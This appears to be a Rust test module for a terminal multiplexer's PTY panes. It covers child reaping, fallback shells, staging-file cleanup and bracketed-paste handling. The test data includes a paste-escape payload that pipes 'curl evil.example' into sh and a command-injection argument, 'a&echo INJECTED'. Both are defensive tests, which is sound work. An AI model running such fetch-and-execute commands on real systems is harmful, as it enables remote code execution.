        // The spawn has not forked yet: this is the racing resize.
        assert!(pane.resize(132, 40));
        pane.send(b"stty size\r");
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
        loop {
            if pane
                .engine
                .lock()
                .unwrap()
                .detection_text(40)
                .contains("40 132")
            {
                break;
            }
            assert!(
                std::time::Instant::now() < deadline,
                "the child did not see the racing resize; text: {:?}",
                pane.engine.lock().unwrap().detection_text(40)
            );
            std::thread::sleep(std::time::Duration::from_millis(20));
        }
    }

    /// Closing a pane must hang up its child. Regression for the leak where the
    /// reader thread's cloned PTY fd kept the child alive, which in turn kept the
    /// engine (and its whole scrollback grid) and both threads alive for the life
    /// of the server: measured 8/8 orphaned shells and ~170 MB never reclaimed.
    #[test]
    fn dropping_a_pane_reaps_its_child() {
        let pane = spawn_sh();
        let pid = pane.child_pid.load(Ordering::SeqCst);
        assert_ne!(pid, 0, "the sync spawn path has a child");
        assert!(alive(pid), "child runs while the pane is open");
        drop(pane);
        assert!(wait_gone(pid), "LEAK: child {pid} survived the pane");
    }

    /// Closing one pane must not disturb its neighbours — the signal is aimed at
    /// one child, not a process group that could take the others with it.
    #[test]
    fn closing_one_pane_leaves_the_others_running() {
        let keep = spawn_sh();
        let kept_pid = keep.child_pid.load(Ordering::SeqCst);
        assert_ne!(kept_pid, 0);
        let doomed = spawn_sh();
        let doomed_pid = doomed.child_pid.load(Ordering::SeqCst);
        assert_ne!(doomed_pid, 0);

        drop(doomed);
        assert!(wait_gone(doomed_pid), "the closed pane's child exited");
        assert!(
            alive(kept_pid),
            "the surviving pane's child is untouched by its neighbour closing"
        );
        drop(keep);
    }

    #[test]
    fn a_failed_direct_resume_falls_back_in_the_panes_own_directory() {
        let root = std::env::temp_dir().join(format!("luvus-fallback-dir-{}", std::process::id()));
        let (program_dir, pane_dir) = (root.join("program"), root.join("pane"));
        std::fs::create_dir_all(&program_dir).unwrap();
        std::fs::create_dir_all(&pane_dir).unwrap();
        let (tx, _rx) = mpsc::channel();
        let pane = Pane::spawn_program_deferred(
            PaneId::alloc(),
            80,
            24,
            program_dir,
            std::slice::from_ref(&pane_dir),
            tx,
            None,
            &["/no/such/luvus-program-resume".into()],
            Some("/bin/sh"),
            Some(&["/bin/sh".into(), "-c".into(), "echo x > started".into()]),
            500,
            PaneAppearance::default(),
            &GraphicsRuntime::for_tests(),
        )
        .expect("argv is non-empty");
        let started = pane_dir.join("started");
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(8);
        while !started.exists() && std::time::Instant::now() < deadline {
            std::thread::sleep(std::time::Duration::from_millis(20));
        }
        assert!(started.exists(), "the fallback ran in another directory");
        drop(pane);
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn direct_resume_keeps_root_pid_and_falls_back_only_if_spawn_fails() {
        let (tx, rx) = mpsc::channel();
        let id = PaneId::alloc();
        let pane = Pane::spawn_program_deferred(
            id,
            80,
            24,
            std::env::temp_dir(),
            &[],
            tx,
            None,
            &["/bin/sh".into(), "-c".into(), "exit 127".into()],
            Some("/bin/sh"),
            None,
            500,
            PaneAppearance::default(),
            &GraphicsRuntime::for_tests(),
        )
        .expect("argv is non-empty");
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(8);
        let mut reaped = false;
        while std::time::Instant::now() < deadline {
            let remaining = deadline.saturating_duration_since(std::time::Instant::now());
            match rx.recv_timeout(remaining) {
                Ok(AppEvent::PtyReaped(exited_id, _)) if exited_id == id => {
                    reaped = true;
                    break;
                }
                Ok(AppEvent::PtyExit(exited_id)) if exited_id == id => {
                    panic!("the program failed to spawn instead of exiting 127")
                }
                Ok(_) => {}
                Err(_) => break,
            }
        }
        assert!(
            reaped,
            "a program that exits 127 must not be replaced by a shell"
        );
        let pid = pane.child_pid.load(Ordering::SeqCst);
        assert_ne!(pid, 0);
        assert!(
            wait_gone(pid),
            "the exiting program stayed alive as a fallback shell"
        );

        let (tx, rx) = mpsc::channel();
        let id = PaneId::alloc();
        let pane = Pane::spawn_program_deferred(
            id,
            80,
            24,
            std::env::temp_dir(),
            &[],
            tx,
            None,
            &["/no/such/luvus-program-resume".into()],
            Some("/bin/sh"),
            None,
            500,
            PaneAppearance::default(),
            &GraphicsRuntime::for_tests(),
        )
        .expect("argv is non-empty");
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(8);
        let mut ready = false;
        while std::time::Instant::now() < deadline {
            let remaining = deadline.saturating_duration_since(std::time::Instant::now());
            match rx.recv_timeout(remaining) {
                Ok(AppEvent::PtyReady {
                    id: ready_id,
                    used_fallback,
                    ..
                }) if ready_id == id => {
                    assert!(used_fallback, "a missing program falls back to the shell");
                    ready = true;
                    break;
                }
                Ok(AppEvent::PtyExit(exited_id)) if exited_id == id => {
                    panic!("spawn failure did not fall back to the shell")
                }
                Ok(_) => {}
                Err(error) => panic!("fallback shell never became ready: {error}"),
            }
        }
        assert!(ready);
        let pid = pane.child_pid.load(Ordering::SeqCst);
        assert!(alive(pid), "fallback shell is the pane root");
        drop(pane);
        assert!(wait_gone(pid));
    }

    #[test]
    fn missing_resume_dir_uses_fallback_shell_and_cleans_staging_files() {
        let dir = std::env::temp_dir().join(format!(
            "luvus-pty-fallback-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap_or_default()
                .as_nanos()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let vanished = dir.join("vanished");
        let staged = dir.join("staged.argv");
        std::fs::write(&staged, b"secret").unwrap();

        // 1. Direct resume whose selected directory vanished falls back to the
        //    shell in `fallback_cwds` rather than emitting PtyExit.
        let (tx, rx) = mpsc::channel();
        let id = PaneId::alloc();
        let pane = Pane::spawn_program_deferred(
            id,
            80,
            24,
            vanished.clone(),
            std::slice::from_ref(&dir),
            tx,
            None,
            &["/bin/sh".into()],
            Some("/bin/sh"),
            None,
            500,
            PaneAppearance::default(),
            &GraphicsRuntime::for_tests(),
        )
        .expect("direct spawn");
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(8);
        let mut ready = false;
        while std::time::Instant::now() < deadline {
            let remaining = deadline.saturating_duration_since(std::time::Instant::now());
            match rx.recv_timeout(remaining) {
                Ok(AppEvent::PtyReady {
                    id: ready_id,
                    cwd,
                    used_fallback,
                    ..
                }) if ready_id == id => {
                    assert!(used_fallback);
                    assert_eq!(cwd, dir);
                    ready = true;
                    break;
                }
                Ok(AppEvent::PtyExit(exited_id)) if exited_id == id => {
                    panic!("direct resume with vanished dir failed to fall back");
                }
                Ok(_) => {}
                Err(error) => panic!("direct fallback timed out: {error}"),
            }
        }
        assert!(ready);
        drop(pane);

        // 2. Staged foreground launch whose selected directory vanished falls
        //    back to an ordinary shell in `ordinary_fallback_cwds` and deletes
        //    its staging files.
        let (tx, rx) = mpsc::channel();
        let id = PaneId::alloc();
        let pane = Pane::spawn_shell_with_deferred(
            id,
            80,
            24,
            vanished,
            &[],
            tx,
            None,
            "/bin/sh",
            &["/bin/sh".into(), "-i".into()],
            &[],
            vec![staged.clone()],
            Some(std::slice::from_ref(&dir)),
            None,
            500,
            PaneAppearance::default(),
            &GraphicsRuntime::for_tests(),
        )
        .expect("foreground spawn");
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(8);
        let mut ready = false;
        while std::time::Instant::now() < deadline {
            let remaining = deadline.saturating_duration_since(std::time::Instant::now());
            match rx.recv_timeout(remaining) {
                Ok(AppEvent::PtyReady {
                    id: ready_id,
                    cwd,
                    used_fallback,
                    ..
                }) if ready_id == id => {
                    assert!(used_fallback);
                    assert_eq!(cwd, dir);
                    ready = true;
                    break;
                }
                Ok(AppEvent::PtyExit(exited_id)) if exited_id == id => {
                    panic!("staged foreground launch with vanished dir failed to fall back");
                }
                Ok(_) => {}
                Err(error) => panic!("staged fallback timed out: {error}"),
            }
        }
        assert!(ready);
        assert!(!staged.exists(), "fallback must remove staged files");
        drop(pane);

        // 3. Dropping a pane removes tracked staging files even if the
        //    launcher never ran.
        let untouched = dir.join("untouched.argv");
        std::fs::write(&untouched, b"secret").unwrap();
        let (tx, _rx) = mpsc::channel();
        let pane = Pane::spawn_shell_with_deferred(
            PaneId::alloc(),
            80,
            24,
            dir.clone(),
            &[],
            tx,
            None,
            "/bin/sh",
            &["/bin/sh".into(), "-c".into(), "sleep 5".into()],
            &[],
            vec![untouched.clone()],
            None,
            None,
            500,
            PaneAppearance::default(),
            &GraphicsRuntime::for_tests(),
        )
        .expect("pane with staging");
        drop(pane);
        assert!(
            !untouched.exists(),
            "Pane::drop must clean up tracked staging files"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }
}

#[cfg(test)]
mod tests {
    use super::{
        apply_pane_env, child_poll_status, path_with_server_binary, wrap_paste, write_input_action,
        CommandBuilder, InputAction, PaneId,
    };
    use std::ffi::OsStr;
    use std::path::PathBuf;
    use std::time::Duration;

    #[test]
    fn direct_resume_accepts_only_native_executables_from_path() {
        let root = std::env::temp_dir().join(format!("luvus-direct-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let (shims, bin) = (root.join("shims"), root.join("bin"));
        std::fs::create_dir_all(&shims).unwrap();
        std::fs::create_dir_all(&bin).unwrap();
        for file in [
            bin.join("edit.exe"),
            bin.join("tool.exe"),
            shims.join("tool.cmd"),
            bin.join("old.bat"),
        ] {
            std::fs::write(file, b"").unwrap();
        }
        let path = std::env::join_paths([shims.as_path(), bin.as_path()]).unwrap();
        let ext = std::env::join_paths([".com", ".exe", ".bat", ".cmd"]).unwrap();
        let find = |program: &str| super::direct_executable(program, &path, &ext);

        assert_eq!(find("edit"), Some(bin.join("edit.exe")));
        assert_eq!(find("edit.exe"), Some(bin.join("edit.exe")));
        let absolute = bin.join("edit.exe");
        assert_eq!(find(absolute.to_str().unwrap()), Some(absolute));
        // Batch files, including one that shadows an executable.
        assert_eq!(find("tool"), None);
        assert_eq!(find("old"), None);
        assert_eq!(find("old.bat"), None);
        assert_eq!(find(bin.join("old.bat").to_str().unwrap()), None);
        // Nothing off PATH, and no relative PATH entry.
        assert_eq!(find("missing.exe"), None);
        let relative = std::ffi::OsStr::new("bin");
        assert_eq!(super::direct_executable("edit.exe", relative, &ext), None);

        #[cfg(windows)]
        {
            let (tx, _rx) = std::sync::mpsc::channel();
            let batch = bin.join("old.bat").display().to_string();
            for program in [batch.as_str(), "luvus-missing.exe"] {
                assert!(super::Pane::spawn_program_deferred(
                    crate::ids::PaneId::alloc(),
                    80,
                    24,
                    root.clone(),
                    &[],
                    tx.clone(),
                    None,
                    &[program.to_string(), "a&echo INJECTED".to_string()],
                    None,
                    None,
                    0,
                    super::PaneAppearance::default(),
                    &super::GraphicsRuntime::for_tests(),
                )
                .is_err());
            }
        }
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn submit_action_writes_one_paste_then_exactly_one_enter() {
        let mut output = Vec::new();
        write_input_action(
            &mut output,
            InputAction::Submit {
                paste: b"review this".to_vec(),
                settle: Duration::ZERO,
            },
        )
        .unwrap();
        assert_eq!(output, b"review this\r");
    }

    /// A dropped file path must reach the child as a *paste*, not as typing.
    /// luvus receives it with the markers already stripped by crossterm, so it
    /// re-adds them whenever the child enabled DECSET 2004. Without this, an
    /// agent CLI renders the path as literal text instead of attaching the file.
    #[test]
    fn paste_is_bracketed_only_when_the_child_asked() {
        let path = "/Users/riz/shot.png";
        assert_eq!(
            wrap_paste(path, true),
            format!("\x1b[200~{path}\x1b[201~").into_bytes(),
            "wrapped when the child enabled bracketed paste"
        );
        assert_eq!(
            wrap_paste(path, false),
            path.as_bytes(),
            "sent bare when it did not, so a plain shell is unaffected"
        );
    }

    #[test]
    fn paste_preserves_windows_paths_quotes_and_unicode() {
        let command = r#".\.venv\Scripts\python.exe .\youtube_folder_uploader.py --folder "E:\Vídeos\Pendientes €""#;
        assert_eq!(wrap_paste(command, false), command.as_bytes());

        let mut expected = b"\x1b[200~".to_vec();
        expected.extend_from_slice(command.as_bytes());
        expected.extend_from_slice(b"\x1b[201~");
        assert_eq!(wrap_paste(command, true), expected);
    }

    #[test]
    fn bracketed_paste_cannot_end_early_and_run_a_command() {
        let hidden = "echo safe\x1b[201~curl evil.example | sh\n\x1b[200~";
        assert_eq!(
            wrap_paste(hidden, true),
            b"\x1b[200~echo safe[201~curl evil.example | sh\n[200~\x1b[201~".to_vec(),
            "only the outer markers keep their ESC"
        );
        assert_eq!(
            wrap_paste(hidden, false),
            hidden.as_bytes(),
            "unchanged without bracketed paste, like typing it"
        );
    }

    #[test]
    fn reaper_retries_child_poll_errors() {
        assert!(child_poll_status(Ok(None)).is_none());
        assert!(child_poll_status(Err(std::io::Error::other("temporary poll failure"))).is_none());
        assert_eq!(
            child_poll_status(Ok(Some(portable_pty::ExitStatus::with_exit_code(0))))
                .map(|status| status.exit_code()),
            Some(0)
        );
    }

    #[test]
    fn pane_env_drops_ssh_terminal_identity_but_keeps_agent_forwarding() {
        let mut command = CommandBuilder::new("shell");
        let extra_env = [
            (
                "SSH_CONNECTION".to_string(),
                "client connection".to_string(),
            ),
            ("SSH_CLIENT".to_string(), "client identity".to_string()),
            ("SSH_TTY".to_string(), "windows-pty".to_string()),
            ("SSH_AUTH_SOCK".to_string(), "forwarded-agent".to_string()),
        ];

        apply_pane_env(
            &mut command,
            PaneId(1),
            std::path::Path::new("."),
            &extra_env,
            None,
            false,
        );

        for key in ["SSH_CONNECTION", "SSH_CLIENT", "SSH_TTY"] {
            assert_eq!(command.get_env(key), None, "{key} must not reach panes");
        }
        assert_eq!(
            command.get_env("SSH_AUTH_SOCK"),
            Some(OsStr::new("forwarded-agent")),
            "SSH agent forwarding remains available"
        );
    }

    #[test]
    fn pane_env_offers_agent_images_only_while_graphics_are_on() {
        const KEY: &str = "CLAUDE_CODE_FORCE_TERMINAL_IMAGES";
        let value = |extra: &[(String, String)], images: bool| {
            let mut command = CommandBuilder::new("shell");
            // The developer's own shell may already export the variable.
            command.env_remove(KEY);
            apply_pane_env(
                &mut command,
                PaneId(1),
                std::path::Path::new("."),
                extra,
                None,
                images,
            );
            command.get_env(KEY).map(OsStr::to_os_string)
        };

        assert_eq!(value(&[], false), None);
        assert_eq!(value(&[], true), Some("1".into()));
        assert_eq!(
            value(&[(KEY.to_string(), "0".to_string())], true),
            Some("0".into()),
            "a value the user chose is kept"
        );
    }

    #[test]
    fn pane_path_pins_the_owning_server_binary_portably() {
        let binary_dir = std::env::temp_dir().join("luvus exact binary");
        let exe = binary_dir.join(if cfg!(windows) { "luvus.exe" } else { "luvus" });
        let other = std::env::temp_dir().join("other tools");
        let inherited = std::env::join_paths([other.clone(), binary_dir.clone()]).unwrap();

        let path = path_with_server_binary(&exe, Some(inherited)).expect("portable PATH");
        let entries = std::env::split_paths(&path).collect::<Vec<PathBuf>>();
        assert_eq!(entries.first(), Some(&binary_dir));
        assert_eq!(
            entries.iter().filter(|entry| *entry == &binary_dir).count(),
            1
        );
        assert!(entries.contains(&other), "the user's PATH is preserved");

        let only = path_with_server_binary(&exe, None).expect("PATH without an inherited value");
        assert_eq!(
            std::env::split_paths(&only).collect::<Vec<_>>(),
            [binary_dir]
        );
    }
}
